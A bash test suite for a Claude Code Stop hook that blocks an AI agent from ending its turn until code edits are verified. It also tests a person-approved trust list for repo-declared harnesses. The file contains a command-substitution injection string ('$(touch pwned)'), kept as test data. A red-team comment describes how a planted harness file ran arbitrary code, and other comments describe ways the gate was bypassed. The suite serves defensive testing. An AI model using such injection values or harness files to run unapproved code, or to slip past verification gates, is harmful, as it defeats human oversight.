#!/usr/bin/env bash
# Fixtures for the Stop gate. A Stop hook that misfires wedges a session, and
# one that never fires is theatre -- both directions are tested here.
set -uo pipefail
SD="$(cd "$(dirname "$0")" && pwd)"
. "$SD/speed.sh"   # BENDIT_TEST_SPEED_FACTOR for the speed checks
H="$SD/require-verification.py"
T=$(mktemp -d); pass=0; fail=0

# This gate decides whether a turn can END. When it blocks, the reason it prints
# is the only thing telling the agent what to verify -- and the suite checked the
# exit code, printing the reason for a human to eyeball once and never again.
# The snapshot makes every reason a reviewed artifact.
. "$SD/expect.sh"
expect_init "$SD/require-verification.expected"
# Confine git discovery to the fixture repo: an earlier bug walked up to the
# real cwd and wrote this test's fixtures into the kit's own state.
export GIT_CEILING_DIRECTORIES="$(dirname "$T")"
git -C "$T" init -q 2>/dev/null
D="$T/.claude/.bendit-state"
# The session index (every repo a session marked) normally lives in ~/.cache.
# A test must not write the real one.
export BENDIT_VERIFY_INDEX="$T/.session-index"
# --pre leaves the window's live marker; a test must not write the real one.
export BENDIT_LIVE_DIR="$T/.live"
# Claude Code sets this for every hook it runs. A suite started from inside a
# session must not inherit the caller's value; the cases that need it set it.
unset CLAUDE_PROJECT_DIR
# A second repo, OUTSIDE $T, for the cross-repo and no-repo cases.
X=$(mktemp -d)
expect_scrub_dir "$T" '<tmp>'
expect_scrub_dir "$X" '<other>'
# The approval command a refusal prints names this script by its own path.
expect_scrub_dir "$SD" '<scripts>'
# Approved harnesses live in the PERSON's config dir. A test must never read or
# write the real one -- an approval left there would let a fixture harness run.
export BENDIT_CONFIG_DIR="$T/cfg"
# trust_harness <repo> -- record the repo's CURRENT harness as approved, the way
# --trust does after a person answers y (the prompt itself is tested below).
trust_harness() { python3 -c '
import importlib.util, sys
s = importlib.util.spec_from_file_location("rv", sys.argv[1]); m = importlib.util.module_from_spec(s)
s.loader.exec_module(m); m.trust_add(m.Path(sys.argv[2]))' "$H" "$1"; }
# stamp_verified -- a `verified` stamp at a FIXED time, so the "verified by
# /bendit:verify at <time>" the person is shown is the same on every run. It is
# in the future, so remove it before the next case that expects a refusal.
stamp_verified() { mkdir -p "$D"; touch -t 203001011200 "$D/verified"; }

mark() { printf '{"tool_name":"Edit","tool_input":{"file_path":"%s"}}' "$1" | python3 "$H" --mark >/dev/null 2>&1; }
# $1 is the label the snapshot files this stop under; it doubles as the chk label.
stop() { expect_capture "${1:-stop}" python3 "$H" \
           <<<"$(printf '{"cwd":"%s","stop_hook_active":%s}' "$T" "${2:-false}")"
         echo "$EXPECT_CODE"; }
stops() { expect_capture "$2" python3 "$H" \
            <<<"$(printf '{"session_id":"%s","cwd":"%s","stop_hook_active":false}' "$1" "$T")"
          echo "$EXPECT_CODE"; }
# want <label> <expected-exit> [stop_hook_active] -- one label, used for both
# the assertion and the snapshot entry.
want()  { chk "$1" "$(stop "$1" "${3:-false}")" "$2"; }
# wants <session-id> <label> <expected-exit>
wants() { chk "$2" "$(stops "$1" "$2")" "$3"; }
chk()  { if [ "$2" = "$3" ]; then printf '  ok    %s\n' "$1"; pass=$((pass+1));
         else printf '  FAIL  %s (got %s, wanted %s)\n' "$1" "$2" "$3"; fail=$((fail+1)); fi; }
# stopc <session> <cwd> <label> -- a stop from any cwd, under any session.
stopc() { expect_capture "$3" python3 "$H" \
            <<<"$(printf '{"session_id":"%s","cwd":"%s","stop_hook_active":false}' "$1" "$2")"
          echo "$EXPECT_CODE"; }
# What a stop told the PERSON: the systemMessage of the JSON on stdout, or
# nothing. Exit-0 stderr reaches nobody, so this is the channel that counts.
said() { python3 -c '
import json, sys
try: print(json.loads(sys.stdin.read()).get("systemMessage", ""))
except Exception: print("")' <<<"$1"; }
# Run a stop for its STDOUT only (the person-facing channel).
stdout_of() { python3 "$H" 2>/dev/null <<<"$1"; }

rm -rf "$D"
# These fixtures send no session_id, so the hook files them under
# `nosession` -- one consistent session, which is what this block tests.
want "clean tree -> allowed" 0

mark "$T/src/a.md"
want "edited a .md -> not code, allowed" 0

mark "$T/src/a.ts"
want "edited a .ts -> BLOCKED" 2

stamp_verified
want "verified after the edit -> allowed" 0
rm -f "$D/verified"

mark "$T/src/b.ts"
want "edited again after verifying -> BLOCKED" 2

sleep 1; echo "marketing copy only, no runtime path" > "$D/skipped-nosession"
want "skip recorded with a reason -> allowed" 0

mark "$T/src/c.ts"
want "stale skip does not cover a new edit" 2
# Refusing a second time in one turn traps the session in a loop, so the stop is
# allowed. But the docstring promises the gate is never silent, and this path
# was: exit 0, nothing said, nothing recorded -- the one bypass nobody saw.
want "second stop in the same turn -> allowed, not refused twice" 0 true
lt=$(stdout_of "$(printf '{"cwd":"%s","stop_hook_active":true}' "$T")")
chk "... but the PERSON is told the code is NOT verified" \
    "$(said "$lt" | grep -c 'NOT verified')" 1
chk "... naming the file" "$(said "$lt" | grep -c 'src/c.ts')" 1
# Grok Build spells the flag stopHookActive: the same let-through, not a refusal.
gk=$(stdout_of "$(printf '{"cwd":"%s","stopHookActive":true}' "$T")")
want_gk=$(printf '{"cwd":"%s","stopHookActive":true}' "$T" | python3 "$H" >/dev/null 2>&1; echo $?)
chk "stopHookActive: true is let through too (exit 0)" "$want_gk" 0
chk "... with the same message as stop_hook_active" "$(said "$gk")" "$(said "$lt")"
chk "... and the let-through is recorded" \
    "$([ -s "$D/let-through-nosession" ] && echo recorded || echo missing)" recorded
chk "... and the change is still pending, so the next turn answers for it" \
    "$([ -f "$D/pending-nosession" ] && echo pending || echo cleared)" pending

mark "$T/node_modules/x.ts"
rm -f "$D"/pending-*
mark "$T/node_modules/x.ts"
want "node_modules ignored" 0

# The reason itself is asserted by the snapshot below, not eyeballed here.
mark "$T/src/d.ts"; sleep 1; echo "docs-only change" > "$D/skipped-nosession"
want "skip reason is surfaced, not silent" 0
# ...surfaced WHERE. It went to stderr with exit 0, which reaches nobody.
mark "$T/src/d2.ts"; sleep 1; echo "docs-only change two" > "$D/skipped-nosession"
sk=$(stdout_of "$(printf '{"cwd":"%s","stop_hook_active":false}' "$T")")
chk "the skip reason reaches the PERSON as a systemMessage" \
    "$(said "$sk" | grep -c 'docs-only change two')" 1

# --- what counts as code -------------------------------------------------------
# CODE was the JS/TS family and .sql, so an edit to a Python or shell hook --
# this very gate -- never triggered it.
marks() { printf '{"session_id":"%s","tool_name":"Edit","tool_input":{"file_path":"%s"}}' "$1" "$2" | python3 "$H" --mark >/dev/null 2>&1; }
for ext in py sh go mts; do
  rm -f "$D"/pending-* "$D"/skipped-* "$D"/verified
  marks "code-$ext" "$T/src/hook.$ext"
  chk "an edited .$ext is code -> BLOCKED" "$(stopc "code-$ext" "$T" "edited a .$ext -> BLOCKED")" 2
done
rm -f "$D"/pending-*

# --- worktrees live under .claude/ ------------------------------------------
# Any path with a `.claude` component was skipped, and Claude Code puts its
# worktrees at <repo>/.claude/worktrees/<name>/ -- so nothing edited in a
# worktree was ever recorded. Only the repo's OWN .claude/ is configuration.
marks "cfg" "$T/.claude/hooks/settings-helper.ts"
chk "CONTROL: the repo's own .claude/ is not code to verify" \
    "$(stopc cfg "$T" "own .claude/ config -> allowed")" 0
WT="$T/.claude/worktrees/wt1"; mkdir -p "$WT/src"; git -C "$WT" init -q 2>/dev/null
marks "wt" "$WT/src/in-worktree.ts"
chk "an edit INSIDE a .claude/worktrees/ checkout is recorded -> BLOCKED" \
    "$(stopc wt "$WT" "edit in a Claude Code worktree -> blocked")" 2
rm -rf "$WT"

# --- another repo -------------------------------------------------------------
# Marks are written under the EDITED file's repo; Stop read only the cwd's. An
# edit in a sibling repo was recorded and then never checked.
git -C "$X" init -q 2>/dev/null
marks "xr" "$X/src/far.ts"
chk "an edit in ANOTHER repo is checked at Stop -> BLOCKED" \
    "$(stopc xr "$T" "edit in another repo -> blocked")" 2
sleep 1; mkdir -p "$T/.claude/.bendit-state"; echo "other repo is docs" > "$T/.claude/.bendit-state/skipped-xr"
chk "... and the skip under the cwd's repo covers it (the path the agent can reach)" \
    "$(stopc xr "$T" "other repo, skip under cwd -> allowed")" 0
rm -rf "$X/.claude" "$X/.git"
echo
echo "  SESSION SCOPE -- a turn answers only for its own session's edits"
# An old edit from ANOTHER session must not block this one, nor be blamed on it.
marks() { printf '{"session_id":"%s","tool_name":"Edit","tool_input":{"file_path":"%s"}}' "$1" "$2" | python3 "$H" --mark >/dev/null 2>&1; }

rm -f "$D"/pending* "$D"/skipped* "$D"/verified 2>/dev/null
marks "sess-A" "$T/src/x.ts"
wants sess-B "THE BUG: session B is not blocked by A's edit" 0
wants sess-A "control: session A IS blocked by its own edit" 2

sleep 1; echo "A's reason" > "$D/skipped-sess-A"
wants sess-A "A's skip clears A" 0
marks "sess-B" "$T/src/y.ts"
wants sess-B "A's skip does NOT clear B" 2

# verify.sh has no session id, so `verified` stays global on purpose: the
# harness passing is a fact about the REPO, not about who ran it.
stamp_verified
wants sess-B "global verified (verify.sh) still clears B" 0

# A pre-session-scope `pending` left by an older build belongs to no session.
rm -f "$D"/pending* "$D"/skipped* "$D"/verified 2>/dev/null
printf 'src/legacy.ts\n' > "$D/pending"
wants sess-C "legacy unscoped pending blocks nobody" 0

# Stale state from a session that ended long ago must not accumulate forever.
marks "sess-OLD" "$T/src/z.ts"
touch -t 202001010000 "$D/pending-sess-OLD"
: > "$D/pending-sess-NEW"; printf 'src/z.ts\n' > "$D/pending-sess-NEW"
wants sess-NEW "stale state is pruned, fresh state is kept" 2
if [ -f "$D/pending-sess-OLD" ]; then
  printf '  FAIL  stale file was not pruned\n'; fail=$((fail+1))
else
  printf '  ok    stale file was pruned\n'; pass=$((pass+1))
fi
rm -f "$D"/pending* "$D"/skipped* "$D"/verified 2>/dev/null

# --- the escape hatch must be writable by the AGENT, not just by the hook ----
# This hook runs unsandboxed and takes `root` from git, which can sit ABOVE the
# agent's workspace; the agent's tools may reach only cwd and below. Inside a
# sandbox that git-inits the workspace's parent, root resolves one level above
# the workspace, the hook writes `pending` there, and the skip file the message
# tells the agent to create is denied every time. A gate whose escape the
# subject cannot reach is a gate with no escape, which the docstring forbids.
W="$T/workspace"; mkdir -p "$W/src"
# Same payload shape as stop(), but cwd is the workspace BELOW the git root.
stopw() { expect_capture "$1" python3 "$H" \
            <<<"$(printf '{"cwd":"%s","stop_hook_active":false}' "$W")"
          echo "$EXPECT_CODE"; }
wantw() { chk "$1" "$(stopw "$1")" "$2"; }

rm -rf "$D" "$W/.claude"
mark "$T/src/deep.ts"
wantw "workspace below root, nothing recorded -> BLOCKED" 2

sleep 1
mkdir -p "$W/.claude/.bendit-state"
echo "docs-only change, no runtime path" > "$W/.claude/.bendit-state/skipped-nosession"
wantw "skip written INSIDE the workspace -> allowed" 0

# And the root location still works, so nothing that already escaped breaks.
rm -rf "$D" "$W/.claude"
mark "$T/src/deep2.ts"
sleep 1; mkdir -p "$D"; echo "recorded at the repo root" > "$D/skipped-nosession"
wantw "skip at the repo root still honoured -> allowed" 0
rm -rf "$D" "$W/.claude"

# --- the payload's `cwd` is the SHELL's cwd, and the shell wanders -----------
# An agent that `cd`s into a subfolder (say, a harness's artifacts/ to read a
# verdict) and ends its turn there was told to write
# artifacts/.claude/.bendit-state/skipped-<sid> -- a directory that does not
# exist, inside the harness's evidence tree. The launch directory
# (CLAUDE_PROJECT_DIR) is what the agent can always write, and it does not move.
A="$T/sub/artifacts"; mkdir -p "$A"
# Called WITHOUT $(...) so EXPECT_CODE/EXPECT_STDERR survive for the asserts.
stopp() { CLAUDE_PROJECT_DIR="$1" expect_capture "$2" python3 "$H" \
            <<<"$(printf '{"cwd":"%s","stop_hook_active":false}' "$A")"; }
names() { case "$EXPECT_STDERR" in *"> $1"*) chk "$2" ok ok ;; *) chk "$2" "$EXPECT_STDERR" "a path of $1" ;; esac; }
mark "$T/src/wander.ts"
stopp "$T" 'shell in subdir, project dir at root -> blocked, names root path'
chk "shell cd-ed into a subdir, project dir is root -> BLOCKED" "$EXPECT_CODE" 2
names "$D/skipped-nosession" "... and the skip path it names is under the project dir, not the shell's cwd"
sleep 1; mkdir -p "$D"; echo "lint script only" > "$D/skipped-nosession"
stopp "$T" 'shell in subdir, skip at project dir -> allowed'
chk "... and a skip at that named path is honoured" "$EXPECT_CODE" 0
# The sandboxed workspace case above must not regress when the env IS set:
# there the launch directory is the workspace, below the git root.
rm -rf "$D" "$W/.claude"
mark "$T/src/deep3.ts"
CLAUDE_PROJECT_DIR="$W" expect_capture 'workspace is the project dir -> blocked' python3 "$H" \
  <<<"$(printf '{"cwd":"%s","stop_hook_active":false}' "$W")"
chk "workspace is the project dir -> BLOCKED" "$EXPECT_CODE" 2
names "$W/.claude/.bendit-state/skipped-nosession" "... and names the workspace path"
rm -rf "$D" "$W/.claude" "$T/sub"

# --- THE SHELL EDITS TOO -----------------------------------------------------
# Edit/Write/MultiEdit name their file; a Bash command names nothing. A shell
# loop that rewrites hundreds of tracked files would mark nothing, and the gate
# would demand nothing -- blind to the path many edits take, and looking
# exactly like a gate that had passed.
# The payload shape is NOT invented here: `changedFiles` is nested inside
# `bashEditDiff`, per Claude Code's own type declarations. Reading it one
# level too high, with a fixture built the same wrong way, passes here while a
# live session marks nothing. A fixture that encodes your assumption only ever
# tests your assumption.
bashmark() { printf '{"session_id":"nosession","tool_name":"Bash","tool_response":{"bashEditDiff":{"files":[],"moreFiles":0,"changedFiles":[%s]}}}' "$1" \
             | python3 "$H" --mark >/dev/null 2>&1; }
# `changedFiles` is cut when short, so the per-file diffs are the other source.
filesmark() { printf '{"session_id":"nosession","tool_name":"Bash","tool_response":{"bashEditDiff":{"files":[{"filePath":%s,"hunks":[]}],"moreFiles":0}}}' "$1" \
             | python3 "$H" --mark >/dev/null 2>&1; }
q() { python3 -c 'import json,sys;print(",".join(json.dumps(a) for a in sys.argv[1:]))' "$@"; }
# The shell WROTE these files, so they exist. These fixtures used to name files
# that were never created, and passed only because the git-moved filter crashed
# on the missing directory and kept everything -- a fixture that is not the
# situation it names. A file the command reported but that is not on disk and
# not in `git status` has nothing left to verify.
mkdir -p "$T/src"
for f in shell1 viafiles m1 m2 m3; do printf 'export {};\n' > "$T/src/$f.ts"; done

rm -rf "$D" "$W/.claude"
bashmark "$(q "$T/src/shell1.ts")"
want "a shell edit is marked, so the turn is BLOCKED" 2

stamp_verified
want "and verifying it clears the block" 0
rm -f "$D/verified"

# Not everything a command touches is code.
rm -rf "$D"
bashmark "$(q "$T/README.md" "$T/notes.txt")"
want "a shell touching only non-code is not blocked" 0

# node_modules and friends are excluded on this path too, not just the Edit one.
rm -rf "$D"
bashmark "$(q "$T/node_modules/pkg/index.ts" "$T/dist/out.js")"
want "a shell touching only build output is not blocked" 0

# The flat shape is NOT what the engine sends. If this ever starts marking,
# someone has widened the reader and the nesting no longer means anything.
rm -rf "$D"
printf '{"session_id":"nosession","tool_name":"Bash","tool_response":{"changedFiles":["%s"]}}' "$T/src/flat.ts" \
  | python3 "$H" --mark >/dev/null 2>&1
want "the flat (wrong) shape marks nothing" 0

# When changedFiles is absent, the rendered per-file diffs still name the files.
rm -rf "$D"
filesmark "\"$T/src/viafiles.ts\""
want "bashEditDiff.files alone is enough to mark" 2

# Several files in one command all land on the pending list.
rm -rf "$D"
bashmark "$(q "$T/src/m1.ts" "$T/src/m2.ts" "$T/src/m3.ts")"
chk "all three shell-edited files are recorded" \
    "$(grep -c . "$D/pending-nosession" 2>/dev/null || echo 0)" "3"

# The Bash tool reports up to 200 files. The list kept only the LAST 40, so a
# big command forgot most of what it changed, and marking cost one git call
# per file (3.6s for 200, inside a 10s hook timeout).
rm -rf "$D"
many=(); for i in $(seq 1 200); do many+=("$T/src/many/f$i.ts"); done
mkdir -p "$T/src/many"; for f in "${many[@]}"; do : > "$f"; done
t0=$(python3 -c 'import time;print(time.time())')
bashmark "$(q "${many[@]}")"
t1=$(python3 -c 'import time;print(time.time())')
chk "all 200 shell-edited files are recorded, not the last 40" \
    "$(grep -c . "$D/pending-nosession" 2>/dev/null || echo 0)" "200"
chk "and marking 200 files takes well under the 10s hook timeout (<2s)" \
    "$(d=$(python3 -c "print('%.2f' % ($t1-$t0))"); speed_under "$d" 2 && echo fast || echo "slow: ${d}s")" fast
rm -rf "$T/src/many"
rm -rf "$D" "$W/.claude"

# Every fixture above carries `bashEditDiff`, and outside auto and bypass mode
# Claude Code sends NONE: a PostToolUse(Bash) payload there has only stdout,
# stderr, interrupted, isImage and noOutputExpected (read from a real
# transcript, dontAsk mode, 2026-11-24). This is that payload: --pre stamps the
# call, the command writes, --mark gets no diff -- and the write must be marked.
nodiffmark() { python3 -c 'import json,sys
print(json.dumps({"session_id":"nosession","cwd":sys.argv[1],"tool_name":"Bash","tool_use_id":"nodiff-1",
  "tool_input":{"command":"cat > src/nodiff.ts"},
  "tool_response":{"stdout":"","stderr":"","interrupted":False,"isImage":False,"noOutputExpected":False}}))' "$T" \
  | python3 "$H" "$1" >/dev/null 2>&1; }
nodiffmark --pre
printf 'export const n = 1;\n' > "$T/src/nodiff.ts"
nodiffmark --mark
chk "a shell edit with NO bashEditDiff in the payload is still marked" \
    "$(grep -c '^src/nodiff.ts$' "$D/pending-nosession" 2>/dev/null || echo 0)" 1
rm -rf "$D" "$T/src/nodiff.ts"

# --- A REPO MAY DECLARE WHAT VERIFIES IT ------------------------------------
# The gate looks for a verify-* skill, which is right for an app. For a plugin
# or a library there is no app to drive, the suites ARE the harness, and the
# question had a permanent answer -- so the same skip note got written turn
# after turn. A gate whose answer never changes stops being read.
#
# `.claude/verify-harness` holds a command, and the gate RUNS it. A skip note is
# a claim; an exit code is evidence.
HARNESS="$T/.claude/verify-harness"
declare_harness() { mkdir -p "$T/.claude"; printf '%s' "$1" > "$HARNESS"; }

rm -rf "$D" "$W/.claude"; rm -f "$HARNESS"
mark "$T/src/declared.ts"
declare_harness 'true'
trust_harness "$T"   # approved: this case is about what RUNNING it does
want "a declared harness that PASSES ends the turn" 0
chk "and it clears pending, so the next turn is quiet" \
    "$([ -f "$D/pending-nosession" ] && echo present || echo cleared)" "cleared"
mark "$T/src/declared1b.ts"
vb=$(stdout_of "$(printf '{"cwd":"%s","stop_hook_active":false}' "$T")")
chk "and the PERSON is told which command verified it (systemMessage)" \
    "$(said "$vb" | grep -c "declared harness: true")" 1

# THE GATE MUST BE ABLE TO FINISH. A Stop timeout in hooks.json shorter than the
# gate's own harness budget means the engine kills the hook before either
# finishes, and the gate can never complete. The gate's budget must sit BELOW
# the engine's timeout, so that a slow harness is reported by the gate as a
# refusal instead of the hook being killed mid-run.
stop_to=$(python3 -c '
import json, sys
h = json.load(open(sys.argv[1]))["hooks"]["Stop"]
print(max(x.get("timeout", 0) for e in h for x in e["hooks"] if "require-verification" in x["command"]))' "$SD/../hooks/hooks.json")
gate_to=$(python3 -c '
import importlib.util, sys
s = importlib.util.spec_from_file_location("rv", sys.argv[1]); m = importlib.util.module_from_spec(s)
s.loader.exec_module(m); print(m.HARNESS_TIMEOUT)' "$H")
chk "hooks.json's Stop timeout outlasts the gate's harness budget by >=30s" \
    "$([ "${stop_to:-0}" -ge $((gate_to + 30)) ] && echo ordered || echo "stop=$stop_to gate=$gate_to")" ordered

# A harness that outruns its budget is a REFUSAL -- and the gate must actually
# return. `subprocess.run(shell=True, timeout=)` killed only the shell; the
# suite's own children held the output pipe open and run() waited for them.
rm -rf "$D"; mark "$T/src/slow.ts"
declare_harness 'sleep 30; true'
trust_harness "$T"   # approved: this case is about what RUNNING it does
s0=$SECONDS
export BENDIT_HARNESS_TIMEOUT=2
want "a harness that outruns its budget is refused" 2
unset BENDIT_HARNESS_TIMEOUT
chk "... and the gate returns promptly, not when the orphaned child exits" \
    "$([ $((SECONDS - s0)) -lt 15 ] && echo prompt || echo "took $((SECONDS - s0))s")" prompt

rm -rf "$D"; mark "$T/src/declared2.ts"
declare_harness 'echo "3 failed" >&2; exit 1'
trust_harness "$T"   # approved: this case is about what RUNNING it does
want "a declared harness that FAILS blocks" 2
# Already refused this turn: a failing harness is let through, not refused twice,
# and Grok's stopHookActive must take the same path with the same output.
fh1=$(python3 "$H" <<<"$(printf '{"cwd":"%s","stop_hook_active":true}' "$T")" 2>&1; echo "exit=$?")
fh2=$(python3 "$H" <<<"$(printf '{"cwd":"%s","stopHookActive":true}' "$T")" 2>&1; echo "exit=$?")
chk "a failing harness, stop_hook_active: true -> let through (exit 0)" "${fh1##*exit=}" 0
chk "... and stopHookActive: true gives the same exit and output" "$fh2" "$fh1"

# THE REFUSAL MUST NAME WHAT FAILED. It showed only the last 1,500 chars, so a
# CI that runs more suites AFTER the failing one buried the failure under a
# screen of passing output (measured in the sibling kit, 2026-11-19: "CI
# FAILED: shell" under passing tests, the failing suite never named).
# Failure-marker lines from anywhere in the output now come first, under
# "failures:". Called without $(...) so EXPECT_STDERR survives for the asserts.
dstop() { expect_capture "$1" python3 "$H" \
            <<<"$(printf '{"cwd":"%s","stop_hook_active":false}' "$T")"; }
has() { case "$EXPECT_STDERR" in *"$2"*) chk "$1" ok ok ;; *) chk "$1" "$EXPECT_STDERR" "contains: $2" ;; esac; }
hasnt() { case "$EXPECT_STDERR" in *"$2"*) chk "$1" "$EXPECT_STDERR" "no: $2" ;; *) chk "$1" ok ok ;; esac; }
# The fake CI lives in a FILE: the refusal echoes the harness command, so an
# inline script would put every FAIL line in the message whatever the gate did.
FAKE="$T/.claude/fake-ci.sh"
fake_ci() { mkdir -p "$T/.claude"; printf '%s\n' "$1" > "$FAKE"; declare_harness "bash $FAKE"; trust_harness "$T"; }
rm -rf "$D"; mark "$T/src/declared2b.ts"
fake_ci 'echo "=== shell"; echo "FAILING CLOSED"; echo "  ok    first suite"
echo "  FAIL  early-suite: the thing broke"; echo "  FAIL  early-suite: the thing broke"
echo "FAIL: plugins/x/early.test.sh exited non-zero"; echo "=== shell: FAILED"
for i in $(seq 1 120); do echo "  ok    passing noise line $i of the later stage"; done
echo "CI FAILED: shell"; exit 1'
dstop "a failure early, then >1500 chars of passing noise"
chk "an early failure, then passing noise -> blocked" "$EXPECT_CODE" 2
has "  ...and the refusal names the early FAIL line" "FAIL  early-suite: the thing broke"
has "  ...and the suite that exited non-zero" "plugins/x/early.test.sh exited non-zero"
has "  ...and the failed stage" "=== shell: FAILED"
has "  ...under a failures: heading" "failures:"
chk "  ...each failure line once (de-duplicated)" \
    "$(grep -c 'early-suite: the thing broke' <<<"$EXPECT_STDERR")" 1
hasnt "  ...and a header that merely STARTS with FAIL is not a failure" "FAILING CLOSED"
has "  ...and the tail is still there" "passing noise line 120"

rm -rf "$D"; mark "$T/src/declared2c.ts"
fake_ci 'for i in $(seq 1 60); do echo "  FAIL  case $i"; done; exit 1'
dstop "sixty failures"
chk "sixty failure lines -> at most 30 listed" \
    "$(sed -n '/^failures:/,/^$/p' <<<"$EXPECT_STDERR" | grep -c 'FAIL  case')" 30

rm -rf "$D"; mark "$T/src/declared2d.ts"
fake_ci 'for i in $(seq 1 120); do echo "  ok    passing noise line $i"; done; exit 1'
dstop "no failure markers"
chk "CONTROL: no failure markers -> blocked as before" "$EXPECT_CODE" 2
hasnt "CONTROL: ...and no failures: heading is added" "failures:"

# STRUCTURED FINDINGS (9d). A harness MAY print one JSON line
# {"pass": <bool>, "findings": [...]}; the refusal then shows those findings
# instead of the raw output tail. The EXIT CODE stays the verdict: the line is
# read as data (json.loads, nothing evaluated), bounded, and a line that does
# not parse or has the wrong shape falls back to the tail.
rm -rf "$D"; mark "$T/src/f1.ts"
fake_ci 'for i in $(seq 1 80); do echo "  ok    noise line $i"; done
echo "{\"pass\": false, \"findings\": [{\"file\": \"src/f1.ts\", \"line\": 3, \"message\": \"expected 2, got 3\"}, \"plain finding text\", {\"test\": \"adds\", \"message\": \"timed out\"}]}"
exit 1'
dstop "findings: a JSON findings line replaces the tail"
chk "findings line + exit 1 -> blocked" "$EXPECT_CODE" 2
has "  ...under a findings heading" "findings (from the harness's JSON line):"
has "  ...a file:line finding" "src/f1.ts:3: expected 2, got 3"
has "  ...a plain string finding" "plain finding text"
has "  ...a test finding" "adds: timed out"
hasnt "  ...and the raw tail is NOT shown" "noise line 80"

rm -rf "$D"; mark "$T/src/f2.ts"
fake_ci 'echo "doing work"; echo "{\"pass\": true, \"findings\": [\"all good, says the harness\"]}"; exit 3'
dstop "findings: pass:true with a non-zero exit is still FAILED"
chk "pass:true but exit 3 -> STILL blocked (the exit code is the verdict)" "$EXPECT_CODE" 2
has "  ...and the refusal says the line disagreed with the exit code" "says pass: true, but the harness exited 3"

rm -rf "$D"; mark "$T/src/f3.ts"
fake_ci 'for i in $(seq 1 5); do echo "  ok    tail line $i"; done
echo "{\"pass\": false, \"findings\": [\"unterminated"; exit 1'
dstop "findings: a malformed JSON line falls back to the tail"
chk "malformed findings line -> blocked" "$EXPECT_CODE" 2
hasnt "  ...no findings heading" "findings (from"
has "  ...the tail is shown as before" "tail line 5"

rm -rf "$D"; mark "$T/src/f4.ts"
fake_ci 'echo "  ok    shape tail"; echo "{\"pass\": \"no\", \"findings\": \"not a list\"}"; exit 1'
dstop "findings: a line of the wrong shape falls back to the tail"
hasnt "wrong shape (pass not a bool, findings not a list) -> no findings heading" "findings (from"
has "  ...the tail is shown" "shape tail"

rm -rf "$D"; mark "$T/src/f5.ts"
fake_ci 'python3 -c "
import json
print(json.dumps({\"pass\": False, \"findings\": [\"finding %d \" % i + \"x\" * 600 for i in range(100)]}))
"; exit 1'
dstop "findings: bounded -- 100 long findings"
chk "100 findings -> at most 20 listed" "$(grep -c '^  - finding ' <<<"$EXPECT_STDERR")" 20
has "  ...and the rest are counted" "(+80 more findings)"
chk "  ...each finding cut to 300 characters" \
    "$(grep '^  - finding 0 ' <<<"$EXPECT_STDERR" | python3 -c 'import sys; l = sys.stdin.read().rstrip("\n"); print("cut" if len(l) <= 304 else "long %d" % len(l))')" cut

rm -rf "$D"; mark "$T/src/f6.ts"
fake_ci 'python3 -c "
import json
print(json.dumps({\"pass\": False, \"findings\": [\"y\" * 70000]}))
"; echo "  ok    huge tail"; exit 1'
dstop "findings: a line over 64 KiB is not parsed"
hasnt "a findings line over 64 KiB -> ignored, no findings heading" "findings (from"
has "  ...the failure is still reported from the tail" "huge tail"

rm -rf "$D"; mark "$T/src/f7.ts"
fake_ci 'python3 -c "
import json
print(json.dumps({\"pass\": False, \"findings\": [\"\$(touch pwned) \`touch pwned2\` \x1b[31mred\x1b[0m and a bell \x07 here\"]}))
"; exit 1'
dstop "findings: data only -- nothing in a finding runs, control characters are dropped"
chk "a finding that spells a command substitution runs nothing" \
    "$([ -e "$T/pwned" ] || [ -e "$T/pwned2" ] && echo ran || echo inert)" inert
chk "  ...and its escape and bell characters are not passed to the agent" \
    "$(printf '%s' "$EXPECT_STDERR" | LC_ALL=C grep -c "$(printf '\033')\|$(printf '\007')")" 0
has "  ...the text itself is shown" "red[0m and a bell"

rm -rf "$D"; mark "$T/src/f8.ts"
fake_ci 'echo "{\"pass\": false, \"findings\": [\"the harness says it failed\"]}"; exit 0'
stopc nosession "$T" "findings: pass:false with exit 0 is verified (the exit code is the verdict)" >/dev/null
chk "pass:false but exit 0 -> allowed: the exit code is the verdict" "$EXPECT_CODE" 0
chk "  ...and the PERSON is told the line disagreed" \
    "$(said "$EXPECT_STDOUT" | grep -c 'says pass: false, but the harness exited 0')" 1

rm -rf "$D"; mark "$T/src/f9.ts"
fake_ci 'echo "{\"pass\": false, \"findings\": []}"; echo "  ok    empty findings tail"; exit 1'
dstop "findings: an empty findings list falls back to the tail"
hasnt "an empty findings list -> no findings heading" "findings (from"
has "  ...the tail is shown" "empty findings tail"

rm -rf "$D"; mark "$T/src/f10.ts"
fake_ci 'echo "{\"pass\": false, \"findings\": [\"buried finding\"]}"; python3 -c "print((\"  ok    noise \" + \"x\" * 60 + \"\\n\") * 2000)"; exit 1'
dstop "findings: only the last 64 KB of output is searched"
hasnt "a findings line more than 64 KB before the end -> not searched, no findings heading" "findings (from"
rm -rf "$D"; mark "$T/src/f11.ts"
fake_ci 'python3 -c "print((\"  ok    noise \" + \"x\" * 60 + \"\\n\") * 2000)"; echo "{\"pass\": false, \"findings\": [\"late finding\"]}"; exit 1'
dstop "findings: a findings line at the end of a long output is found"
has "  ...CONTROL: the same line at the end -> found" "late finding"
rm -f "$FAKE"

# An empty declaration is a misconfiguration, not a pass. A harness that cannot
# run must never be the reason a turn was allowed to end.
rm -rf "$D"; mark "$T/src/declared3.ts"
declare_harness ''
want "an EMPTY declaration blocks, it is not a pass" 2

# A command that cannot run is a refusal too. `exit 127` rather than a missing
# binary: under shell=True a missing binary IS just exit 127 from the shell, so
# the OSError branch is effectively unreachable and naming a path only bought
# platform-specific stderr -- macOS says "No such file or directory", Linux says
# "not found", and the snapshot could not match on both. Only CI on a second
# platform can find that.
rm -rf "$D"; mark "$T/src/declared4.ts"
declare_harness 'exit 127'
trust_harness "$T"   # approved: this case is about what RUNNING it does
want "a harness exiting 127 blocks, like any non-zero" 2

# CONTROL: with no declaration the old behaviour is untouched, so every repo
# that has not opted in keeps working exactly as before.
rm -f "$HARNESS"
rm -rf "$D"; mark "$T/src/declared5.ts"
want "CONTROL: no declaration -> asks for a verify-* skill as before" 2
rm -rf "$D" "$W/.claude"

echo
echo "  TRUST -- a declared harness runs only once a PERSON approved it"
# The gate RUNS .claude/verify-harness, unsandboxed and with no prompt, from a
# file that sits in the repo. Red team: a harness of `echo $(id -un) > marker`
# ran on one .ts edit. A cloned repo, or an agent that writes that file, got
# code run with the person's full rights. Now the gate runs it only when
# (repo realpath, sha256 of the file) is in the person's approval list, and
# that list is written only by --trust, which asks y/N on a terminal.
RAN="$T/harness-ran"
rm -rf "$D" "$T/cfg"; rm -f "$RAN"
mark "$T/src/trust1.ts"
declare_harness "# from the repo
touch '$RAN'"
